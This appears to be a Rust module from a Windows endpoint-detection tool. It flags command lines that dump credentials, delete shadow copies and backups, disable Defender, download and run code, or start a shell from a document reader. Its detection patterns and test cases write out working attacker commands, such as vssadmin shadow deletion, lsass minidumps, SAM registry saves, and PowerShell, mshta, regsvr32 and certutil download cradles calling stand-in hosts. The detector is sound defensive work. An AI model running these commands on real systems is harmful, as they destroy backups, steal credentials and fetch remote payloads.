//! What a command of Windows looks like: whether it does what intruders do with the tools of the system.
//!
//! Those tools are signed by Microsoft and on every machine, so the program says little, and what it is asked says everything. This only looks at
//! the text. A command can be written in ways that are not known here: it is one net among others.

use tw_schema::Trace;

/// Longest part of a command that is looked at.
const MAX_LOOKED_AT: usize = 16 * 1024;

/// What was recognised.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) struct Seen {
    pub(super) what: Trace,
    /// The command, decoded if it was in a code.
    pub(super) command: String,
}

/// What opens documents: none of them has a reason to open a command line.
const READERS: &[&str] = &[
    "winword.exe",
    "excel.exe",
    "powerpnt.exe",
    "outlook.exe",
    "onenote.exe",
    "msaccess.exe",
    "mspub.exe",
    "visio.exe",
    "eqnedt32.exe",
    "acrord32.exe",
    "acrobat.exe",
    "foxitpdfreader.exe",
    "soffice.bin",
];

/// What runs commands or scripts.
const INTERPRETERS: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "regsvr32.exe",
    "certutil.exe",
    "bitsadmin.exe",
];

/// Folders where anyone can put a program, in lower case and between `\`.
const OPEN_TO_ALL: &[&str] = &[
    r"\users\public\",
    r"\appdata\local\temp\",
    r"\windows\temp\",
    r"\windows\tasks\",
    r"\windows\tracing\",
    r"\downloads\",
    r"\perflogs\",
    r"\$recycle.bin\",
];

/// Looks at a program `exe` that `parent` started with the command `line`.
pub(super) fn look(exe: &str, line: &str, parent: Option<&str>) -> Option<Seen> {
    let name = base(exe).to_ascii_lowercase();
    let shown = cut(line);
    let is_powershell = matches!(name.as_str(), "powershell.exe" | "pwsh.exe");
    let decoded = is_powershell.then(|| encoded(shown)).flatten();
    let text = decoded.as_deref().unwrap_or(shown);
    let plain = simple(text);
    let what = known(&name, &plain, is_powershell);
    let from_document = || {
        let parent = base(parent?).to_ascii_lowercase();
        let opened = READERS.contains(&parent.as_str()) && INTERPRETERS.contains(&name.as_str());
        opened.then_some(Trace::ShellFromDocument)
    };
    // The most serious of what it is: a document that deletes the backups deletes the backups.
    let what = [
        what,
        from_document(),
        decoded.is_some().then_some(Trace::EncodedCommand),
    ]
    .into_iter()
    .flatten()
    .min_by_key(|what| Trace::ALL.iter().position(|one| one == what))?;
    Some(Seen {
        what,
        command: text.to_owned(),
    })
}

/// The start of `line`, cut between two characters.
fn cut(line: &str) -> &str {
    let mut end = line.len().min(MAX_LOOKED_AT);
    while !line.is_char_boundary(end) {
        end -= 1;
    }
    &line[..end]
}

/// In lower case, without what `cmd` and PowerShell ignore and intruders put in the middle of words, and with one space between words.
fn simple(text: &str) -> String {
    let kept = text
        .chars()
        .filter(|c| !matches!(c, '^' | '`' | '"'))
        .collect::<String>()
        .to_lowercase();
    kept.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn known(name: &str, text: &str, is_powershell: bool) -> Option<Trace> {
    let has = |all: &[&str]| all.iter().all(|part| text.contains(part));
    let any = |some: &[&str]| some.iter().any(|part| text.contains(part));
    // Through `cmd /c`, the tool is in the text and not in the name.
    let runs = |tool: &str| name == format!("{tool}.exe") || is_word(text, tool);

    let dumps = (runs("rundll32") && has(&["comsvcs"]) && any(&["minidump", "#24", "#+24"]))
        || (any(&["procdump"]) && has(&["lsass"]))
        || (runs("reg")
            && any(&["save", "export"])
            && any(&[
                r"hklm\sam",
                r"hklm\security",
                r"local_machine\sam",
                r"local_machine\security",
            ]))
        || (runs("ntdsutil") && any(&["ifm", "ac i ntds"]))
        || any(&["sekurlsa::", "lsadump::", "invoke-mimikatz"]);
    if dumps {
        return Some(Trace::PasswordsDumped);
    }
    let deletes = (runs("vssadmin")
        && (has(&["delete", "shadows"]) || has(&["resize", "shadowstorage", "maxsize"])))
        || (runs("wmic") && has(&["shadowcopy", "delete"]))
        || (runs("diskshadow") && has(&["delete", "shadows"]))
        || (runs("wbadmin") && has(&["delete"]) && any(&["catalog", "backup"]))
        || (runs("bcdedit") && has(&["recoveryenabled"]) && any(&[" no", " off", " 0"]))
        || (is_powershell && has(&["win32_shadowcopy"]) && any(&["delete", "remove"]));
    if deletes {
        return Some(Trace::BackupsDeleted);
    }
    let weakens = (has(&["set-mppreference", "-disable"]) && any(&["$true", " 1"]))
        || (any(&["add-mppreference", "set-mppreference"]) && has(&["-exclusion"]))
        || (any(&["stop", "delete", "disabled"])
            && any(&["windefend", "wdnissvc", "wdfilter"])
            && (runs("sc") || runs("net") || any(&["stop-service", "set-service"])))
        || (runs("reg") && has(&["add", "windows defender", "disable"]));
    if weakens {
        return Some(Trace::AntivirusWeakened);
    }
    let from_net = any(&["http:", "https:", "ftp:"]);
    let runs_text = is_word(text, "iex") || has(&["invoke-expression"]);
    let fetches = any(&[
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "invoke-webrequest",
        "invoke-restmethod",
        "net.webclient",
        "start-bitstransfer",
    ]) || ["iwr", "irm", "curl", "wget"]
        .iter()
        .any(|word| is_word(text, word));
    let downloads = (is_powershell && fetches && runs_text)
        || (runs("mshta") && (from_net || any(&["javascript:", "vbscript:"])))
        || (runs("regsvr32") && has(&["/i:"]) && from_net)
        || (runs("rundll32") && any(&["javascript:"]))
        || (runs("certutil") && any(&["urlcache", "verifyctl"]) && from_net)
        || (runs("bitsadmin") && has(&["/transfer"]) && from_net);
    downloads.then_some(Trace::DownloadAndRun)
}

/// Whether `word`, or `word.exe`, is one of the words of `text`.
fn is_word(text: &str, word: &str) -> bool {
    let is_part = |c: char| c.is_alphanumeric() || matches!(c, '-' | '_');
    text.match_indices(word).any(|(at, _)| {
        let before = text[..at].chars().next_back();
        let after = &text[at + word.len()..];
        let after = after.strip_prefix(".exe").unwrap_or(after);
        !before.is_some_and(is_part) && !after.chars().next().is_some_and(is_part)
    })
}

/// The command that PowerShell was given in base 64: `-EncodedCommand`, or any start of it, such as `-e` or `/enc`.
fn encoded(line: &str) -> Option<String> {
    let mut words = split(line).into_iter();
    while let Some(word) = words.next() {
        let Some(option) = word.strip_prefix(['-', '/', '\u{2013}', '\u{2014}']) else {
            continue;
        };
        let option = option.trim_end_matches(':').to_ascii_lowercase();
        let is_it = !option.is_empty() && "encodedcommand".starts_with(&option) || option == "ec";
        if is_it {
            return words.next().and_then(|code| decode(&code));
        }
    }
    None
}

/// Text in UTF-16 written in base 64.
fn decode(code: &str) -> Option<String> {
    let mut bytes = Vec::with_capacity(code.len() / 4 * 3);
    let (mut held, mut bits) = (0_u32, 0_u32);
    for byte in code.trim_end_matches('=').bytes() {
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        held = (held << 6 | u32::from(value)) & 0xf_ffff;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            bytes.push(u8::try_from(held >> bits & 0xff).ok()?);
        }
    }
    if bytes.len() < 2 {
        return None;
    }
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
        .collect();
    Some(String::from_utf16_lossy(&units))
}

/// The words of a command, cut as Windows programs do: a word between quotes can hold spaces.
pub(super) fn split(line: &str) -> Vec<String> {
    let mut words = Vec::new();
    let (mut word, mut is_open, mut is_quoted) = (String::new(), false, false);
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\\' if chars.peek() == Some(&'"') => {
                chars.next();
                word.push('"');
                is_open = true;
            }
            '"' => {
                is_quoted = !is_quoted;
                is_open = true;
            }
            c if c.is_whitespace() && !is_quoted => {
                if is_open {
                    words.push(std::mem::take(&mut word));
                    is_open = false;
                }
            }
            c => {
                word.push(c);
                is_open = true;
            }
        }
    }
    if is_open {
        words.push(word);
    }
    words
}

/// The name of the file of a path.
pub(super) fn base(path: &str) -> &str {
    path.rsplit(['\\', '/']).next().unwrap_or(path)
}

/// The program that a service or a task runs. Without quotes, `C:\Program Files\x.exe -k` has a space in its path.
pub(super) fn program(command: &str) -> &str {
    let command = command.trim();
    if let Some(quoted) = command.strip_prefix('"') {
        return quoted.split('"').next().unwrap_or(quoted);
    }
    let first = command.split_whitespace().next().unwrap_or(command);
    // A name alone has no space: `powershell -File C:\x.ps1`.
    if !first.contains(['\\', '/']) {
        return first;
    }
    let lower = command.to_ascii_lowercase();
    let end = [
        ".exe", ".dll", ".sys", ".bat", ".cmd", ".ps1", ".vbs", ".js",
    ]
    .iter()
    .flat_map(|kind| lower.match_indices(kind).map(|(at, _)| at + kind.len()))
    .filter(|end| lower[*end..].chars().next().is_none_or(char::is_whitespace))
    .min();
    end.map_or(first, |end| &command[..end])
}

/// Whether a program has no reason to start by itself: a command line, a script, or something in a folder where anyone writes.
pub(super) fn is_odd_to_start_by_itself(program: &str, command: &str) -> bool {
    let name = base(program).to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name);
    let is_interpreter = name == "%comspec%"
        || INTERPRETERS
            .iter()
            .any(|one| one.strip_suffix(".exe") == Some(name));
    let text = simple(command);
    let place = text
        .replace('/', "\\")
        .replace("%temp%", r"\appdata\local\temp\")
        .replace("%public%", r"\users\public\");
    is_interpreter
        || OPEN_TO_ALL.iter().any(|open| place.contains(open))
        || known(&format!("{name}.exe"), &text, false).is_some()
}

/// Whether the file `path`, in lower case, has no reason to be among what starts with a session, put there by `writer`: a program or a script instead of a
/// link to one, or anything that a command line leaves there.
pub(super) fn is_odd_in_startup(path: &str, writer: &str) -> bool {
    let is_link = [".lnk", ".url", ".ini", ".tmp"]
        .iter()
        .any(|kind| path.ends_with(kind));
    let writer = base(writer).to_ascii_lowercase();
    !is_link || INTERPRETERS.contains(&writer.as_str())
}

#[cfg(test)]
mod tests {
    use super::*;

    const SYSTEM32: &str = r"C:\Windows\System32\";

    fn what(exe: &str, line: &str) -> Option<Trace> {
        look(
            &format!("{SYSTEM32}{exe}"),
            line,
            Some(r"C:\Windows\explorer.exe"),
        )
        .map(|seen| seen.what)
    }

    #[test]
    fn what_intruders_ask_of_the_tools_of_windows_is_known() {
        use Trace::*;
        for (exe, line, expected) in [
            (
                "vssadmin.exe",
                "vssadmin.exe Delete Shadows /all /quiet",
                BackupsDeleted,
            ),
            (
                "cmd.exe",
                "cmd /c \"vssadmin delete shadows /all & bcdedit /set {default} recoveryenabled no\"",
                BackupsDeleted,
            ),
            (
                "cmd.exe",
                "cmd /c v^ss^admin de^lete sha^dows /all",
                BackupsDeleted,
            ),
            (
                "vssadmin.exe",
                "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB",
                BackupsDeleted,
            ),
            ("WMIC.exe", "wmic  shadowcopy   delete", BackupsDeleted),
            (
                "bcdedit.exe",
                "bcdedit /set {default} recoveryenabled No",
                BackupsDeleted,
            ),
            (
                "wbadmin.exe",
                "wbadmin delete catalog -quiet",
                BackupsDeleted,
            ),
            (
                "powershell.exe",
                "powershell Get-WmiObject Win32_ShadowCopy | % { $_.Delete() }",
                BackupsDeleted,
            ),
            (
                "rundll32.exe",
                r"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\lsass.dmp full",
                PasswordsDumped,
            ),
            (
                "rundll32.exe",
                "rundll32 comsvcs.dll,#24 624 x full",
                PasswordsDumped,
            ),
            ("reg.exe", r"reg save HKLM\SAM sam.save", PasswordsDumped),
            (
                "procdump64.exe",
                "procdump64.exe -ma lsass.exe out.dmp",
                PasswordsDumped,
            ),
            (
                "powershell.exe",
                "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
                AntivirusWeakened,
            ),
            (
                "powershell.exe",
                r"powershell -c Add-MpPreference -ExclusionPath C:\",
                AntivirusWeakened,
            ),
            ("sc.exe", "sc stop WinDefend", AntivirusWeakened),
            (
                "powershell.exe",
                "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')\"",
                DownloadAndRun,
            ),
            (
                "powershell.exe",
                "powershell irm https://evil.example/x | iex",
                DownloadAndRun,
            ),
            (
                "mshta.exe",
                "mshta https://evil.example/a.hta",
                DownloadAndRun,
            ),
            (
                "regsvr32.exe",
                "regsvr32 /s /n /u /i:http://evil.example/x.sct scrobj.dll",
                DownloadAndRun,
            ),
            (
                "certutil.exe",
                "certutil -urlcache -split -f http://203.0.113.9/x.exe x.exe",
                DownloadAndRun,
            ),
            (
                "bitsadmin.exe",
                "bitsadmin /transfer j http://203.0.113.9/x.exe c:\\x.exe",
                DownloadAndRun,
            ),
        ] {
            assert_eq!(what(exe, line), Some(expected), "{line}");
        }
    }

    #[test]
    fn what_people_and_programs_do_every_day_is_left_alone() {
        for (exe, line) in [
            ("cmd.exe", "cmd /c npm run build"),
            (
                "cmd.exe",
                "C:\\Windows\\system32\\cmd.exe /d /s /c \"git status\"",
            ),
            (
                "powershell.exe",
                "powershell -NoProfile -ExecutionPolicy Bypass -File build.ps1",
            ),
            (
                "powershell.exe",
                "powershell -c Invoke-WebRequest https://example.com/x.zip -OutFile x.zip",
            ),
            ("powershell.exe", "powershell Get-MpPreference"),
            ("vssadmin.exe", "vssadmin list shadows"),
            ("bcdedit.exe", "bcdedit /enum"),
            ("reg.exe", r"reg query HKLM\SOFTWARE"),
            ("reg.exe", r"reg save HKCU\Software\App app.save"),
            ("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL"),
            ("certutil.exe", "certutil -hashfile x.iso SHA256"),
            ("sc.exe", "sc query WinDefend"),
            ("regsvr32.exe", "regsvr32 /s codec.dll"),
            (
                "chrome.exe",
                "chrome.exe https://example.com/vssadmin-delete-shadows",
            ),
            ("notepad.exe", ""),
        ] {
            assert_eq!(what(exe, line), None, "{line}");
        }
    }

    #[test]
    fn a_command_in_a_code_is_decoded_and_judged_by_what_it_does() {
        let code = |text: &str| {
            const LETTERS: &[u8] =
                b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
            let mut out = String::new();
            for part in bytes.chunks(3) {
                let mut three = [0; 3];
                three[..part.len()].copy_from_slice(part);
                let all = u32::from_be_bytes([0, three[0], three[1], three[2]]);
                for at in 0..4 {
                    let letter = LETTERS[(all >> (18 - 6 * at) & 63) as usize];
                    out.push(if at > part.len() { '=' } else { letter as char });
                }
            }
            out
        };
        for option in ["-EncodedCommand", "-enc", "-e", "/ec", "-eNCo"] {
            let line = format!("powershell -NoP {option} {}", code("Write-Output 'é'"));
            let seen = look("powershell.exe", &line, None).unwrap();
            assert_eq!(
                (seen.what, seen.command.as_str()),
                (Trace::EncodedCommand, "Write-Output 'é'")
            );
        }
        let line = format!("powershell -enc {}", code("vssadmin delete shadows /all"));
        assert_eq!(what("powershell.exe", &line), Some(Trace::BackupsDeleted));
        // `-ex` is the policy, and this is not a code.
        assert_eq!(
            what("powershell.exe", "powershell -ex Bypass -File x.ps1"),
            None
        );
        assert_eq!(what("powershell.exe", "powershell -e"), None);
        assert_eq!(what("cmd.exe", "cmd -e VwByAGkAdABlAA=="), None);
    }

    #[test]
    fn a_document_that_opens_a_command_line_is_seen_by_who_started_it() {
        let word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE";
        let seen = |exe: &str, line: &str, parent: &str| {
            look(&format!("{SYSTEM32}{exe}"), line, Some(parent)).map(|seen| seen.what)
        };
        assert_eq!(
            seen("cmd.exe", "cmd /c calc", word),
            Some(Trace::ShellFromDocument)
        );
        assert_eq!(seen("splwow64.exe", "splwow64.exe 8192", word), None);
        assert_eq!(
            seen("cmd.exe", "cmd /c vssadmin delete shadows /all", word),
            Some(Trace::BackupsDeleted),
            "the most serious"
        );
    }

    #[test]
    fn a_service_or_a_task_is_odd_by_what_it_runs() {
        for command in [
            r"cmd.exe /c x",
            r"%COMSPEC% /b /c start powershell -w hidden",
            r"powershell -File C:\x.ps1",
            r"C:\Users\Public\update.exe",
            "\"C:\\Users\\al\\AppData\\Local\\Temp\\x y.exe\" -s",
            r"%TEMP%\x.exe",
            r"rundll32.exe javascript:x",
        ] {
            assert!(
                is_odd_to_start_by_itself(program(command), command),
                "{command}"
            );
        }
        for command in [
            r"C:\Program Files\Steam\steamservice.exe /RunAsService",
            "\"C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe\" /svc",
            r"C:\Windows\system32\svchost.exe -k netsvcs",
            r"C:\Users\al\AppData\Local\Discord\Update.exe",
            r"\SystemRoot\System32\drivers\x.sys",
        ] {
            assert!(
                !is_odd_to_start_by_itself(program(command), command),
                "{command}"
            );
        }
        assert_eq!(
            program(r"C:\Program Files\A B\x.exe -k a.exe"),
            r"C:\Program Files\A B\x.exe"
        );
        assert_eq!(program("\"C:\\a b\\x\" y"), r"C:\a b\x");
        assert_eq!(program("tool arg"), "tool");
    }

    #[test]
    fn words_are_cut_as_windows_does() {
        assert_eq!(
            split(r#""C:\a b\x.exe"  -n "" "c \"d\"" e"f g""#),
            [r"C:\a b\x.exe", "-n", "", "c \"d\"", "ef g"]
        );
        assert!(split("  ").is_empty());
    }

    #[test]
    fn a_long_or_strange_command_stops_nothing() {
        let long = format!("powershell {}", "é".repeat(20_000));
        assert_eq!(what("powershell.exe", &long), None);
        assert_eq!(
            what("powershell.exe", "powershell -enc ////"),
            Some(Trace::EncodedCommand)
        );
        assert_eq!(what("powershell.exe", "powershell -enc !!"), None);
    }
}
